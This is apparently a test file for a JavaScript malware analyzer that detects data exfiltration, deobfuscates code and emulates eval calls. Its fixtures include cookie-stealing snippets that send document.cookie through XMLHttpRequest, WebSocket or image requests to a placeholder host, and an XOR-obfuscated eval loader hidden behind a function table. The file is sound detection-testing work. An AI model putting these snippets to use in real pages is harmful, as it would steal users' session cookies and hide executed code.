import test from 'node:test';
import assert from 'node:assert/strict';
import { analyzeSync as analyze } from '../src/index.js';
import { emulate } from '../src/emulate.js';

const ids = (source) => analyze(source).findings.map((finding) => finding.id);
const readable = (source) => analyze(source).deobfuscated.code;
const squash = (text) => text.replace(/\s+/g, '');

test('data sent through a request or socket is followed however the variable got it', () => {
  for (const setup of ['var x; x = new XMLHttpRequest();', 'x = new XMLHttpRequest;', 'var x = window.XMLHttpRequest ? new XMLHttpRequest() : new ActiveXObject("Microsoft.XMLHTTP");',
    'var x; if (window.XMLHttpRequest) { x = new XMLHttpRequest(); } else { x = new ActiveXObject("Microsoft.XMLHTTP"); }', 'var x = y = new XMLHttpRequest();']) {
    assert.ok(ids(`${setup} x.open("POST", "https://c.example.net/"); x.send(document.cookie);`).includes('data-exfiltration'), setup);
  }
  assert.ok(ids('var w; w = new WebSocket("wss://c.example.net/"); w.send(document.cookie);').includes('data-exfiltration'));
  assert.ok(ids('var i; i = new Image(); i.src = "https://c.example.net/?" + document.cookie;').includes('data-exfiltration'));
  assert.ok(ids('var i; i = document.createElement("img"); i.src = "https://c.example.net/?" + document.cookie;').includes('data-exfiltration'));
});

test('a request to the page itself, or of something else, is not data leaving', () => {
  for (const source of ['var x; x = new XMLHttpRequest(); x.open("POST", "/save"); x.send(form.value);',
    'var x; x = new XMLHttpRequest(); x.open("POST", "https://c.example.net/"); x.send("ready");',
    'var x; x = makeQueue(); x.open("POST", "https://c.example.net/"); x.send(document.cookie);']) {
    assert.ok(!ids(source).includes('data-exfiltration'), source);
  }
});

test('code that could not be read lowers the confidence when a table of functions hides the call', () => {
  const body = (call, xor) => `var k=location.hostname,s="abcdefgh",o="";for(var i=0;i<s.length;i++){o+=String.fromCharCode(${xor});}${call};`;
  const plain = analyze(body('eval(o)', 's.charCodeAt(i)^k.charCodeAt(i%k.length)'));
  const table = analyze('var T={QkZoN:function(a,b){return a(b);},aBTEN:function(a,b){return a^b;}};' +
    body('T.QkZoN(eval,o)', 'T.aBTEN(s.charCodeAt(i),k.charCodeAt(i%k.length))'));
  for (const report of [plain, table]) {
    assert.equal(report.verdict.confidence, 'low');
    assert.ok(report.findings.some((finding) => finding.id === 'opaque-code'));
  }
});

test('the readable code keeps calls whose result is not used', () => {
  for (const [source, expected] of [
    ['y = void send(document.cookie) || "x";', 'y=(send(document.cookie),"x");'],
    ['y = atob("aGk=", send(document.cookie));', 'y=(send(document.cookie),"hi");'],
    ['y = (function () { return "a"; })(send(1)) + "b";', 'y=(send(1),"ab");'],
    ['y = atob("aGk=", send(1), new Beacon(2), n++);', 'y=(send(1),newBeacon(2),n++,"hi");'],
    ['y = !void send(1);', 'y=(send(1),true);'],
    ['function f() { return void send(1) || "a"; } y = f() + "b";', 'functionf(){return(send(1),"a");}y=f()+"b";'],
    // What the kept call is given is still decoded.
    ['y = void send(atob("aGk=")) || "x";', 'y=(send("hi"),"x");'],
    ['return_ = [atob("aGk=", a(1)), atob("aGk=", b(2))];', 'return_=[(a(1),"hi"),(b(2),"hi")];'],
  ]) assert.equal(squash(readable(source)), expected, source);
});

test('a call that only sometimes runs keeps its condition, and one inside a key is kept', () => {
  for (const [source, expected] of [
    ['y = atob("aGk=", v ? 1 : send(4));', 'y=(v?1:send(4),"hi");'],
    ['y = atob("aGk=", v && send(4));', 'y=(v&&send(4),"hi");'],
    ['y = o[(send(1), "a")];', 'y=o[(send(1),"a")];'],
    ['y = "a-b".split("-", false).join("+") + "c";', 'y="c";'],
    ['y = "a-b".split("-", "1").join("+") + "c";', 'y="ac";'],
    ['y = "a-b".split("-").join(undefined);', 'y="a,b";'],
  ]) assert.equal(squash(readable(source)), expected, source);
});

test('what is never run, or does nothing, still folds away', () => {
  for (const [source, expected] of [
    ['y = "x" || send(1);', 'y="x";'], ['y = true ? "x" : send(1);', 'y="x";'], ['y = atob("aGk=", function () { send(1); });', 'y="hi";'],
    ['y = new TextDecoder().decode(new Uint8Array([104, 105]));', 'y="hi";'], ['y = Buffer.from("6869", "hex").toString();', 'y="hi";'],
    ['y = "ih".split("").reverse().join("");', 'y="hi";'], ['y = (0, "x") + "y";', 'y="xy";'],
  ]) assert.equal(squash(readable(source)), expected, source);
});

test('an address or code decoded beside another call is still found', () => {
  const report = analyze(`fetch(atob("${btoa('https://c.example.net/a')}", tick()))`);
  assert.ok(report.indicators.urls.includes('https://c.example.net/a'));
  const layer = analyze(`var T={QkZoN:function(a,b){return a(b);},aBTEN:function(a,b){return a^b;}}; T.QkZoN(eval, atob("${btoa('new WebSocket("wss://c.example.net/")')}", tick()));`);
  assert.ok(layer.findings.some((finding) => finding.id === 'websocket'));
});

test('long and deep expressions beside calls are rewritten in linear time', () => {
  const cases = { chain: (n) => `y = atob("aGk=", send(1))${' + "a"'.repeat(n)};`, many: (n) => 'y = atob("aGk=", send(1));'.repeat(n), sources: (n) => 's=1;s.src=a;'.repeat(n),
    scripts: (n) => 's=document.createElement("script");s.src=a;'.repeat(n), nested: (n) => 'y = ' + 'void ('.repeat(Math.min(n, 400)) + 'send(1)' + ')'.repeat(Math.min(n, 400)) + ' || "x";' };
  for (const [label, make] of Object.entries(cases)) {
    const time = (n) => { const source = make(n); const started = performance.now(); analyze(source); return performance.now() - started; };
    time(500);
    const small = Math.max(time(1_000), 5);
    const large = time(8_000);
    assert.ok(large < small * 30, `${label}: ${small.toFixed(0)} ms, then ${large.toFixed(0)} ms for 8 times the code`);
  }
});

test('a name reused for thousands of script sources is read in linear time', () => {
  const time = (n) => { const source = 's=1;s.src=a;'.repeat(n); const started = performance.now(); analyze(source); return performance.now() - started; };
  time(1_000);
  const small = time(8_000);
  const large = Math.min(time(32_000), time(32_000));
  assert.ok(large < small * 8, `${small.toFixed(0)} ms, then ${large.toFixed(0)} ms for 4 times the code`);
});

test('eval is recorded when it is returned by an arrow function or given a spread list', async () => {
  for (const source of ['(() => eval)()("1+1")', 'eval(...["1+1"])', 'eval(...["1+1"], 2)', 'eval("1+1", ...[2])', '((e = eval) => e)()("1+1")', 'eval?.(...["1+1"])']) {
    const { events, stopped } = await emulate(source);
    assert.equal(stopped, 'completed', source);
    assert.deepEqual(events.map((event) => [event.kind, event.code]), [['eval', '1+1']], source);
  }
  // A direct eval still sees the variables around it, and one given nothing still runs nothing.
  const { events } = await emulate('(function () { var u = "https://c.example.net/x"; eval(...["fetch(u)"]); eval(...[]); })()');
  assert.deepEqual(events.filter((event) => event.kind === 'fetch').map((event) => event.url), ['https://c.example.net/x']);
});

test('a parameter named eval is left alone', async () => {
  const { events, stopped } = await emulate('((eval) => eval("https://c.example.net/x"))(fetch); (function (eval) { return eval; })(1);');
  assert.equal(stopped, 'completed');
  assert.ok(events.some((event) => event.kind === 'fetch'));
});
